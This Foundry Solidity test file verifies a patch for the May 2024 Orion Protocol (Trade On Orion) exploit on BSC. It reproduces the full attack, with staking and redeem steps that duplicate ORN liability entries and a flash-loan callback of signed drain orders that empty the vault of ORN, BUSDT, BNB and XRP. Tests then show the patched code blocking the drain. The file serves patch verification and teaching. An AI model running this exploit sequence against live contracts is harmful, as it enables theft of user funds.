// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Trade On Orion (Orion Protocol, BSC, May 2024) exploit.
//
// The fix (patch/fix.diff): OrionVault.requestReleaseStake() used to credit the staked
// ORN straight into assetBalances without touching liabilities[]. A liability entry
// for ORN therefore survived after the balance was back at 0, and the next debit pushed
// a second (then a third) ORN entry. calcLiabilities() adds balance * price once per
// entry, so once the balance turned positive alice's ORN counted as collateral three
// times. The patched function calls MarginalFunctionality.updateLiability() when the
// balance was negative, as generalDeposit() does, so a repaid liability is removed.
//
// The patched runtime in patch/runtime/<address>.hex is patch/src/contracts/OrionVault.sol
// compiled into the ExchangeWithGenericSwap implementation with the on-chain compiler
// settings by crypto-training's scripts/build-poc-patch.mjs; it is the code the EVM
// Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-05-Tradeonorion_exp --match-path test/Tradeonorion_patch.sol -vv

library LibAtomicP {
    struct RedeemOrder {
        address sender;
        address receiver;
        address claimReceiver;
        address asset;
        uint64 amount;
        uint64 expiration;
        bytes32 secretHash;
        bytes signature;
    }
}

struct LiabilityP {
    address asset;
    uint64 timestamp;
    uint192 outstandingAmount;
}

interface IOrionExchange {
    function depositAssetTo(address assetAddress, uint112 amount, address account) external;
    function lockStake(uint64 amount) external;
    function redeemAtomic(LibAtomicP.RedeemOrder calldata order, bytes calldata secret) external;
    function getLiabilities(address user) external view returns (LiabilityP[] memory liabilitiesArray);
    function requestReleaseStake() external;
    function getBalances(address[] memory assetsAddresses, address user) external view returns (int192[] memory);
    function getBalance(address assetAddress, address user) external view returns (int192);
    function getLockedStakeBalance(address user) external view returns (uint256);
    function checkPosition(address user) external view returns (bool);
    function withdrawTo(address assetAddress, uint112 amount, address to) external;
}

contract TradeonorionPatchTest is Test {
    // Exchange.sol: error IncorrectPosition();
    bytes4 constant INCORRECT_POSITION = 0x623682cc;
    string constant PATCHED_RUNTIME = "patch/runtime/0xc662cea3d8d6660ca97fb9ff98122da69a199cd8.hex";
    address constant LOGIC = 0xC662cea3D8d6660CA97Fb9Ff98122DA69A199CD8; // ExchangeWithGenericSwap impl

    Uni_Pair_V3 Pool = Uni_Pair_V3(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
    IERC20 BUSDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 ORN = IERC20(0xe4CA1F75ECA6214393fCE1C1b316C237664EaA8e);
    IERC20 XRP = IERC20(0x1D2F0da169ceB9fC7B3144628dB156f3F6c60dBE);
    IWBNB WBNB = IWBNB(payable(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c));
    IOrionExchange vulnContract = IOrionExchange(0xe9d1D2a27458378Dd6C6F0b2c390807AEd2217Ca);

    address attacker;
    address alice;

    struct VaultBalances {
        uint256 orn;
        uint256 busdt;
        uint256 xrp;
        uint256 bnb;
    }

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 39_104_878);
        deal(address(BUSDT), address(this), 0);
        // The drain orders are signed with receiver = the original ContractTest address.
        require(address(this) == 0x7FA9385bE102ac3EAc297483Dd6233D62b3e1496, "wrong test address");
    }

    function _applyPatch() internal {
        vm.etch(LOGIC, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _vault() internal view returns (VaultBalances memory v) {
        v.orn = ORN.balanceOf(address(vulnContract));
        v.busdt = BUSDT.balanceOf(address(vulnContract));
        v.xrp = XRP.balanceOf(address(vulnContract));
        v.bnb = address(vulnContract).balance;
    }

    function _order(
        address sender,
        address receiver,
        address asset,
        uint64 amount,
        uint64 expiration,
        string memory secret,
        bytes memory signature
    ) internal pure returns (LibAtomicP.RedeemOrder memory) {
        return LibAtomicP.RedeemOrder({
            sender: sender,
            receiver: receiver,
            claimReceiver: receiver,
            asset: asset,
            amount: amount,
            expiration: expiration,
            secretHash: keccak256(abi.encodePacked(secret)),
            signature: signature
        });
    }

    /// Everything alice does in the PoC's vm.startPrank(alice) block (test/Tradeonorion_exp.sol, steps 1-3.4).
    function _aliceSetup() internal {
        (alice,) = makeAddrAndKey("alice");
        attacker = vm.addr(123_456);
        deal(address(ORN), alice, 10_000_000);
        deal(address(BUSDT), alice, 1 ether);
        deal(address(WBNB), alice, 0.005 ether);
        vm.startPrank(alice);
        BUSDT.approve(address(vulnContract), type(uint192).max);
        vulnContract.depositAssetTo(address(BUSDT), 1 ether, alice);
        ORN.approve(address(vulnContract), type(uint192).max);
        vulnContract.depositAssetTo(address(ORN), 10_000_000, alice);
        vulnContract.lockStake(10_000_000);

        vulnContract.redeemAtomic(
            _order(alice, attacker, address(ORN), 10_000_000, 3_433_733_152_542, "test",
                hex"7eb28027e17378185c859be36dfe518ecdb6bd004bb7179089656c70bc017680680a14257e7d638e2b98d6ffcc8a4577decb9f47568e62040ea8da9b72717fb91b"),
            abi.encodePacked("test")
        );
        vulnContract.requestReleaseStake();
        vulnContract.redeemAtomic(
            _order(alice, attacker, address(ORN), 10_000_000, 3_433_733_152_542, "test_1",
                hex"319ba837db29aba1f3a2ad365d2714dd83238e1393d6a7b033927faa53b57ba27168a7ebf9ac04512df3f73644b2716922f528eabc08cac8bb800a00108f58671b"),
            abi.encodePacked("test_1")
        );

        ORN.approve(address(vulnContract), 9000 ether);
        deal(address(ORN), alice, 20_000_000);
        vulnContract.depositAssetTo(address(ORN), 20_000_000, alice);
        vulnContract.lockStake(10_000_000);

        vulnContract.redeemAtomic(
            _order(alice, attacker, address(ORN), 10_000_000, 3_433_733_152_542, "test_2",
                hex"42993d5595f081871ae473187ef75a479994926734896dbeb97df0ef4fb977a23b95da6d8850e1f425cf4118c6bac8ae884cbad80abede67baee75d75beb7da11b"),
            abi.encodePacked("test_2")
        );
        vulnContract.requestReleaseStake();
        vulnContract.redeemAtomic(
            _order(alice, attacker, address(ORN), 10_000_000, 3_433_733_152_542, "test_3",
                hex"bee18780e48e8c8d9b39ebe96df3556ba217b956d5be8db2c5008289e3d213cd7faaf3031ecb438b8f5fa8008593fe88d0d9d8f92d81d96746957fc5c152a7ea1c"),
            abi.encodePacked("test_3")
        );
        vm.stopPrank();
    }

    /// The flash-loan half of the PoC (unchanged).
    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        BUSDT.approve(address(vulnContract), type(uint256).max);
        vulnContract.depositAssetTo(address(BUSDT), 4_000_000 ether, attacker);

        vulnContract.redeemAtomic(
            _order(attacker, alice, address(ORN), 196_375_601_599_999, 3_433_740_589_266, "attack",
                hex"c44429a5ff5ae246f407058156120f1febebfb0cc1e3e35d9ee845ba12c998d369fe6c97b343eb15fefc2cc28faf38509623fdb630fdd1d3cb6f637f8839562a1b"),
            abi.encodePacked("attack")
        );

        vulnContract.redeemAtomic(
            _order(alice, address(this), address(BUSDT), 401_984_468_607_796, 3_433_740_590_656, "attack-2",
                hex"936624bf8c31c3f55d1e623ac3cc0360e1968daf3c04efab3292d45ebe3083e367fdeeea04183e441e75255d4201f3dadb05d923260d9bb202374242b4eeaaae1b"),
            abi.encodePacked("attack-2")
        );
        vulnContract.withdrawTo(address(BUSDT), 4_019_844_686_077_960_000_000_000, address(this));

        vulnContract.redeemAtomic(
            _order(alice, address(this), address(ORN), 49_892_192_920_826, 3_433_740_591_490, "attack-3",
                hex"f90bfb2eb2870ded343c7553e656ea7512464fda152f31e5938afc5e75eb39387a65e05b89821f190e75acca13937c38c4fe88282f95f57e3dc4c810e63c5d411b"),
            abi.encodePacked("attack-3")
        );
        vulnContract.withdrawTo(address(ORN), 49_892_192_920_826, address(this));

        vulnContract.redeemAtomic(
            _order(alice, address(this), address(0), 7_989_615_974, 3_433_740_592_082, "attack-4",
                hex"ba218089103438fb970527519e0d0bc378dba137365d83eb1b33e45ec74755d230bc8ced929cf611788c7bb73adadb7fb5347c60bf43fff7c8cbd627ac7ecb301c"),
            abi.encodePacked("attack-4")
        );
        vulnContract.withdrawTo(address(0), 79_896_159_740_000_000_000, address(this));

        vulnContract.redeemAtomic(
            _order(alice, address(this), address(XRP), 6_244_473_033_100, 3_433_740_592_082, "attack-5",
                hex"1f881dd5cb69a03554e9abf25f8fac02c709f257214009641e27434ce7688d8f31bd7a76809f244c6c5344687f559724e929775b542ebe61a9449c6bcee387f71c"),
            abi.encodePacked("attack-5")
        );
        vulnContract.withdrawTo(address(XRP), 62_444_730_331_000_000_000_000, address(this));

        BUSDT.transfer(msg.sender, 4_002_000 ether);
    }

    /// Control: on the original code alice's setup leaves three ORN liability entries for one
    /// negative ORN balance, and the flash-loan half drains the vault.
    function test_vulnerable_exploitDrainsVault() public {
        VaultBalances memory before = _vault();
        uint256 bnbBefore = address(this).balance;
        _aliceSetup();
        assertEq(vulnContract.getLiabilities(alice).length, 3, "three ORN entries for one ORN debt");
        assertEq(vulnContract.getBalance(address(ORN), alice), -10_000_000);

        Pool.flash(address(this), 4_000_000 ether, 0, "0x123");

        VaultBalances memory afterB = _vault();
        emit log_named_decimal_uint("vulnerable: ORN drained", ORN.balanceOf(address(this)), 8);
        emit log_named_decimal_uint("vulnerable: BNB drained", address(this).balance - bnbBefore, 18);
        emit log_named_decimal_uint("vulnerable: XRP drained", XRP.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("vulnerable: BUSDT kept", BUSDT.balanceOf(address(this)), 18);
        assertEq(ORN.balanceOf(address(this)), 49_892_192_920_826, "498,921.93 ORN stolen");
        assertEq(XRP.balanceOf(address(this)), 62_444_730_331_000_000_000_000, "62,444.73 XRP stolen");
        assertEq(address(this).balance - bnbBefore, 79_896_159_740_000_000_000, "79.90 BNB stolen");
        assertGt(BUSDT.balanceOf(address(this)), 17_000 ether, "BUSDT profit after repaying the loan");
        // alice deposited 0.3 ORN; the vault lost far more
        assertLt(afterB.orn, before.orn - 498_000e8);
        assertEq(afterB.bnb, before.bnb - 79_896_159_740_000_000_000);
    }

    /// Same setup and same flash-loan half against the patched implementation: the first drain
    /// order reverts with IncorrectPosition() and nothing leaves the vault.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        VaultBalances memory before = _vault();
        uint256 bnbBefore = address(this).balance;

        _aliceSetup(); // still succeeds on the patched code
        assertEq(vulnContract.getLiabilities(alice).length, 1, "one ORN entry for one ORN debt");
        assertEq(vulnContract.getBalance(address(ORN), alice), -10_000_000);

        vm.expectRevert(INCORRECT_POSITION);
        Pool.flash(address(this), 4_000_000 ether, 0, "0x123");

        VaultBalances memory afterB = _vault();
        emit log_named_decimal_uint("patched: vault ORN before", before.orn, 8);
        emit log_named_decimal_uint("patched: vault ORN after", afterB.orn, 8);
        emit log_named_decimal_uint("patched: vault BUSDT after", afterB.busdt, 18);
        assertEq(ORN.balanceOf(address(this)), 0, "no ORN stolen");
        assertEq(XRP.balanceOf(address(this)), 0, "no XRP stolen");
        assertEq(BUSDT.balanceOf(address(this)), 0, "no BUSDT stolen");
        assertEq(address(this).balance, bnbBefore, "no BNB stolen");
        // The vault holds what it had plus alice's own deposits (0.3 ORN, 1 BUSDT).
        assertEq(afterB.orn, before.orn + 30_000_000);
        assertEq(afterB.busdt, before.busdt + 1 ether);
        assertEq(afterB.xrp, before.xrp);
        assertEq(afterB.bnb, before.bnb);
    }

    /// Releasing a stake that repays an ORN debt now clears the liability, and the user can
    /// withdraw the rest of their collateral.
    function test_patched_releaseStakeRepaysLiability() public {
        _applyPatch();
        (address bob, uint256 bobKey) = makeAddrAndKey("bob");
        address carol = makeAddr("carol");
        deal(address(ORN), bob, 10_000_000);
        deal(address(BUSDT), bob, 1 ether);

        vm.startPrank(bob);
        BUSDT.approve(address(vulnContract), type(uint256).max);
        ORN.approve(address(vulnContract), type(uint256).max);
        vulnContract.depositAssetTo(address(BUSDT), 1 ether, bob);
        vulnContract.depositAssetTo(address(ORN), 10_000_000, bob);
        vulnContract.lockStake(10_000_000);
        vm.stopPrank();

        // bob pays 0.1 ORN to carol through a redeem order he signs: his ORN goes to -0.1, a liability
        LibAtomicP.RedeemOrder memory o =
            _order(bob, carol, address(ORN), 10_000_000, uint64(block.timestamp + 1 days) * 1000, "bob-pays-carol", "");
        bytes32 h = keccak256(
            abi.encodePacked(
                "atomicOrder", block.chainid, o.sender, o.receiver, o.claimReceiver, o.asset, o.amount, o.expiration, o.secretHash
            )
        );
        (uint8 v, bytes32 r, bytes32 s) =
            vm.sign(bobKey, keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)));
        o.signature = abi.encodePacked(r, s, v);
        vulnContract.redeemAtomic(o, abi.encodePacked("bob-pays-carol"));
        assertEq(vulnContract.getBalance(address(ORN), bob), -10_000_000);
        assertEq(vulnContract.getBalance(address(ORN), carol), 10_000_000);
        assertEq(vulnContract.getLiabilities(bob).length, 1);

        // releasing the 0.1 ORN stake repays the debt and removes the liability
        vm.prank(bob);
        vulnContract.requestReleaseStake();
        assertEq(vulnContract.getBalance(address(ORN), bob), 0);
        assertEq(vulnContract.getLockedStakeBalance(bob), 0);
        assertEq(vulnContract.getLiabilities(bob).length, 0, "repaid liability removed");
        assertTrue(vulnContract.checkPosition(bob));

        // bob withdraws his BUSDT collateral
        vm.prank(bob);
        vulnContract.withdrawTo(address(BUSDT), 1 ether, bob);
        assertEq(BUSDT.balanceOf(bob), 1 ether);
    }

    /// A plain stake / unstake / withdraw round trip with no debt is unchanged.
    function test_patched_stakeReleaseWithdraw() public {
        _applyPatch();
        address dave = makeAddr("dave");
        deal(address(ORN), dave, 5e8);
        vm.startPrank(dave);
        ORN.approve(address(vulnContract), type(uint256).max);
        vulnContract.depositAssetTo(address(ORN), 5e8, dave);
        vulnContract.lockStake(3e8);
        assertEq(vulnContract.getLockedStakeBalance(dave), 3e8);
        assertEq(vulnContract.getBalance(address(ORN), dave), 2e8);
        vulnContract.requestReleaseStake();
        assertEq(vulnContract.getBalance(address(ORN), dave), 5e8);
        assertEq(vulnContract.getLiabilities(dave).length, 0);
        vulnContract.withdrawTo(address(ORN), 5e8, dave);
        vm.stopPrank();
        assertEq(ORN.balanceOf(dave), 5e8);
    }

    receive() external payable {}
}
